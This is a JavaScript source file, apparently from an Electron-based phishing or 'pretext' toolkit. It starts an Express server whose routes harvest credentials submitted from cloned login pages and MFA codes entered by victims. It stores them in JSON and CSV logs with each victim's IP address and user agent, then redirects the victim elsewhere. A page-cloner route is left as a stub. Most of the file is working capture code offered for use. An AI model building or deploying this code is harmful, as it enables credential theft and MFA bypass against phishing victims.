const express = require('express');
const path = require('path');
const fs = require('fs');

/**
 * Creates and starts the Express server that replaces PHP endpoints.
 * Serves static files and handles credential/MFA capture routes.
 *
 * @param {string} appRoot - Path to the project root (where dashboard.html lives)
 * @param {string} dataDir - Path for storing captured data files (Electron userData)
 * @returns {Promise<{port: number, close: Function}>}
 */
function startServer(appRoot, dataDir) {
    return new Promise((resolve, reject) => {
        const app = express();

        // Ensure data directory exists
        if (!fs.existsSync(dataDir)) {
            fs.mkdirSync(dataDir, { recursive: true });
        }

        // --- Capture Routes (must be defined before static middleware) ---

        // POST /capture.php — Credential capture (form-urlencoded from login/MFA pages)
        app.post('/capture.php', express.urlencoded({ extended: true }), (req, res) => {
            const now = new Date();
            const timestamp = now.getFullYear() + '-' +
                String(now.getMonth() + 1).padStart(2, '0') + '-' +
                String(now.getDate()).padStart(2, '0') + ' ' +
                String(now.getHours()).padStart(2, '0') + ':' +
                String(now.getMinutes()).padStart(2, '0') + ':' +
                String(now.getSeconds()).padStart(2, '0');

            // Build entry matching PHP's capture.php output format
            const fields = { ...req.body };
            const redirect = fields._redirect || 'https://www.google.com';
            delete fields._redirect;

            const entry = {
                timestamp: timestamp,
                ip: req.ip || '127.0.0.1',
                user_agent: req.headers['user-agent'] || '',
                source: req.headers['referer'] || 'unknown',
                fields: fields
            };

            // Read existing captured.json, append, write back
            const logFile = path.join(dataDir, 'captured.json');
            let existing = [];
            try {
                const raw = fs.readFileSync(logFile, 'utf8');
                existing = JSON.parse(raw);
                if (!Array.isArray(existing)) existing = [];
            } catch (e) {
                existing = [];
            }
            existing.push(entry);
            fs.writeFileSync(logFile, JSON.stringify(existing, null, 2));

            res.redirect(redirect);
        });

        // POST /capture-mfa.php — MFA code capture (JSON body)
        app.post('/capture-mfa.php', express.json(), (req, res) => {
            const data = req.body;

            if (!data) {
                res.status(400).json({ status: 'error' });
                return;
            }

            const now = new Date();
            const timestamp = now.getFullYear() + '-' +
                String(now.getMonth() + 1).padStart(2, '0') + '-' +
                String(now.getDate()).padStart(2, '0') + ' ' +
                String(now.getHours()).padStart(2, '0') + ':' +
                String(now.getMinutes()).padStart(2, '0') + ':' +
                String(now.getSeconds()).padStart(2, '0');

            const entry = {
                timestamp: timestamp,
                email: data.email || '',
                mfaMethod: data.mfaMethod || '',
                mfaCode: data.mfaCode || '',
                userAgent: req.headers['user-agent'] || '',
                ipAddress: req.ip || '127.0.0.1',
                forwardedFor: req.headers['x-forwarded-for'] || ''
            };

            // Append to JSON log (one entry per line)
            const logFile = path.join(dataDir, 'captured_mfa.log');
            fs.appendFileSync(logFile, JSON.stringify(entry) + '\n');

            // Append to CSV
            const csvFile = path.join(dataDir, 'captured_mfa.csv');
            if (!fs.existsSync(csvFile)) {
                fs.writeFileSync(csvFile, 'Timestamp,Email,MFA Method,MFA Code,IP Address\n');
            }
            const csvLine = `"${entry.timestamp}","${entry.email}","${entry.mfaMethod}","${entry.mfaCode}","${entry.ipAddress}"\n`;
            fs.appendFileSync(csvFile, csvLine);

            res.json({ status: 'success' });
        });

        // POST /cloner.php — Stub (not yet implemented)
        app.post('/cloner.php', express.json(), (req, res) => {
            res.json({
                success: false,
                html: '<p>Page cloner backend is not yet implemented in Electron mode.</p>',
                resources: {
                    imagesInlined: 0,
                    scriptsRemoved: 0,
                    trackersStripped: 0,
                    externalUrlsRemaining: 0,
                    externalUrls: []
                }
            });
        });

        // --- Static file serving ---
        app.use(express.static(appRoot));

        // --- Start on random available port ---
        const server = app.listen(0, '127.0.0.1', () => {
            const port = server.address().port;
            console.log(`Pretext server running on http://127.0.0.1:${port}`);
            resolve({
                port: port,
                close: () => {
                    return new Promise((res) => {
                        server.close(() => res());
                    });
                }
            });
        });

        server.on('error', (err) => {
            reject(err);
        });
    });
}

module.exports = { startServer };
